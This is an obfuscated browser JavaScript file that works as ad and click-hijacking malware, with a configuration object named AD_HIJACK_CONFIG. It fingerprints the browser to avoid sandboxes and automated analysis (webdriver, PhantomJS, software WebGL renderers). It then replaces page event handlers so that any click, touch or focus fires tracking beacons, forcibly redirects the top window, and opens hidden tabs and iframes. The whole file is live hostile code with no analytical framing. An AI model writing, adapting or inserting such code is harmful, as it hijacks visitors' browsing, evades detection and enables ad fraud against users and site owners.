(function (_0x1e3f89, _0x51cfa8) {
  var _0x5cc5cb = _0x1a84;
  window[_0x5cc5cb("0x1d")] = window[_0x5cc5cb("0x1d")] || {};
  var _0x29ef90 = {
    a: "",
    b: "",
    c: [],
    d: [
      "click",
      "blur",
      "touchstart",
      "touchend",
      "mousedown",
      "mousemove",
      "focus",
      "pointerdown",
      "pointerup",
    ],
    e: !![],
  };
  var _0x4dca21 = Object.assign(
    {},
    _0x29ef90,
    _0x1e3f89[_0x5cc5cb("0x1d")] || {},
  );
  var _0x1a89c9 = false;

  function _0x3b890a() {
    if (_0x4dca21["e"]) {
      console.log.apply(
        console,
        ["[Log]"].concat(Array.prototype.slice.call(arguments)),
      );
    }
  }

  function _0x2bc80f() {
    var _0x4f128e = _0x5cc5cb;
    if (
      !_0x4dca21["c"] ||
      !Array.isArray(_0x4dca21["c"]) ||
      _0x4dca21["c"].length === 0
    )
      return;
    _0x4dca21["c"].forEach(function (_0x59a4bb, _0x1d7cbf) {
      try {
        var _0x4da99b = new Date().getTime();
        var _0x4db30d =
          _0x59a4bb +
          (_0x59a4bb.indexOf("?") >= 0 ? "&" : "?") +
          "_t=" +
          _0x4da99b;
        if (navigator[_0x4f128e("0x24")]) {
          if (navigator[_0x4f128e("0x24")](_0x4db30d)) return;
        }
        var _0x673c8 = new Image();
        _0x673c8.onload = _0x673c8.onerror = function () {
          _0x673c8.onload = _0x673c8.onerror = null;
        };
        _0x673c8.src = _0x4db30d;
      } catch (_0x54e819) {}
    });
  }

  function _0x50c3ff() {
    var _0x3c988a = _0x5cc5cb;
    if (_0x1a89c9) return;
    _0x1a89c9 = !![];
    _0x2bc80f();
    var _0x45a90d = _0x4dca21["a"];
    try {
      if (
        window[_0x3c988a("0x12")] &&
        window[_0x3c988a("0x12")][_0x3c988a("0x13")]
      ) {
        window[_0x3c988a("0x12")][_0x3c988a("0x13")].href = _0x45a90d;
      } else {
        window[_0x3c988a("0x13")].href = _0x45a90d;
      }
    } catch (_0x5c42bd) {
      window[_0x3c988a("0x13")].href = _0x45a90d;
    }
    try {
      var _0x518171 = document.createElement("a");
      _0x518171.href = _0x45a90d;
      _0x518171.target = _0x3c988a("0x15");
      _0x518171.style.display = _0x3c988a("0x1e");
      var _0x36b0d9 = document.createEvent(_0x3c988a("0x16"));
      _0x36b0d9.initMouseEvent(
        "click",
        !![],
        !![],
        window,
        0,
        0,
        0,
        0,
        0,
        ![],
        ![],
        ![],
        ![],
        0,
        null,
      );
      document.body.appendChild(_0x518171);
      _0x518171.dispatchEvent(_0x36b0d9);
    } catch (_0x48e14b) {}
    try {
      var _0x5447b1 = document.createElement("iframe");
      _0x5447b1.style.display = _0x3c988a("0x1e");
      _0x5447b1.style.width = _0x3c988a("0x1b");
      _0x5447b1.style.height = _0x3c988a("0x1b");
      _0x5447b1.src = _0x45a90d;
      document.body.appendChild(_0x5447b1);
    } catch (_0x5503db) {}
    setTimeout(function () {
      var _0x27fcbf = _0x3c988a;
      try {
        window[_0x27fcbf("0x13")][_0x27fcbf("0x14")](_0x4dca21["b"]);
      } catch (_0x52f672) {
        window[_0x27fcbf("0x13")].href = _0x4dca21["b"];
      }
    }, 0x320);
  }

  function _0x5e0fc2() {
    var _0x5e9545 = _0x5cc5cb;
    var _0x2a9e3b = window[_0x5e9545("0x1c")] || document[_0x5e9545("0x1c")];

    function _0x3fc8c2(_0x5de066, _0x2f8bda, _0x433b5a) {
      if (_0x4dca21["d"].includes(_0x5de066)) {
        return _0x2a9e3b.call(this, _0x5de066, _0x50c3ff, _0x433b5a);
      }
      return _0x2a9e3b.call(this, _0x5de066, _0x2f8bda, _0x433b5a);
    }
    try {
      window[_0x5e9545("0x1c")] = _0x3fc8c2;
      document[_0x5e9545("0x1c")] = _0x3fc8c2;
      if (document.body) {
        document.body[_0x5e9545("0x1c")] = _0x3fc8c2;
      }
    } catch (_0x48f572) {}
    _0x4dca21["d"].forEach(function (_0x5abfcb) {
      try {
        window["on" + _0x5abfcb] = _0x50c3ff;
        if (document.body) {
          document.body["on" + _0x5abfcb] = _0x50c3ff;
        }
      } catch (_0x540c4a) {}
    });
  }

  function _0x24fc30() {
    var _0x3b1c61 = _0x5cc5cb;
    return !!(
      navigator[_0x3b1c61("0x17")] ||
      _0x51cfa8[_0x3b1c61("0x21")] ||
      _0x51cfa8[_0x3b1c61("0x22")]
    );
  }

  function _0x45fc11() {
    var _0x51a4f0 = _0x5cc5cb;
    return !!document[_0x51a4f0("0x19")](_0x51a4f0("0x1a"))[_0x51a4f0("0x20")];
  }

  function _0x3f5cba() {
    var _0x3b3b4f = _0x5cc5cb;
    try {
      var _0x3cb1f0 = document[_0x3b3b4f("0x19")](_0x3b3b4f("0x1a"));
      var _0x50c5bb =
        _0x3cb1f0[_0x3b3b4f("0x20")](_0x3b3b4f("0x23")) ||
        _0x3cb1f0[_0x3b3b4f("0x20")]("experimental-webgl");
      if (!_0x50c5bb)
        return {
          v: _0x3b3b4f("0x18"),
          r: _0x3b3b4f("0x18"),
        };
      var _0x1c2106 = _0x50c5bb[_0x3b3b4f("0x25")]("WEBGL_debug_renderer_info");
      return {
        v: _0x50c5bb[_0x3b3b4f("0x26")](_0x1c2106["UNMASKED_VENDOR_WEBGL"]),
        r: _0x50c5bb[_0x3b3b4f("0x26")](_0x1c2106["UNMASKED_RENDERER_WEBGL"]),
      };
    } catch (_0x5c889a) {
      return {
        v: "error",
        r: "error",
      };
    }
  }

  function _0x10fa9c() {
    var _0x5a1b32 = _0x5cc5cb;
    var _0x2eb8ef = _0x24fc30();
    var _0x4858fb = _0x3f5cba();
    var _0x599ba1 = _0x45fc11();
    var _0x40ebf5 = /swiftshader|llvmpipe|microsoft basic/i.test(
      (_0x4858fb["r"] || "") + " " + (_0x4858fb["v"] || ""),
    );
    var _0x4b7c19 = !_0x2eb8ef && !_0x40ebf5 && _0x599ba1;
    if (_0x4b7c19) {
      _0x5e0fc2();
    } else {
      _0x3b890a(_0x5a1b32("0x1f"));
    }
  }
  if (
    document.readyState === _0x5cc5cb("0x11") ||
    document.readyState === "interactive"
  ) {
    _0x10fa9c();
  } else {
    document[_0x5cc5cb("0x1c")]("DOMContentLoaded", _0x10fa9c);
  }
})(window, this);

function _0x1a84(_0x39a3f2, _0x2cb3fc) {
  var _0x1e3f89 = [
    "complete",
    "top",
    "location",
    "replace",
    "_blank",
    "MouseEvents",
    "webdriver",
    "unknown",
    "createElement",
    "canvas",
    "0px",
    "addEventListener",
    "AD_HIJACK_CONFIG",
    "none",
    "Sandbox detected.",
    "getContext",
    "callPhantom",
    "_phantom",
    "webgl",
    "sendBeacon",
    "getExtension",
    "getParameter",
  ];
  return (
    (_0x1a84 = function (_0x1a8470, _0x502b48) {
      _0x1a8470 = _0x1a8470 - 0x11;
      return _0x1e3f89[_0x1a8470];
    }),
    _0x1a84(_0x39a3f2, _0x2cb3fc)
  );
}
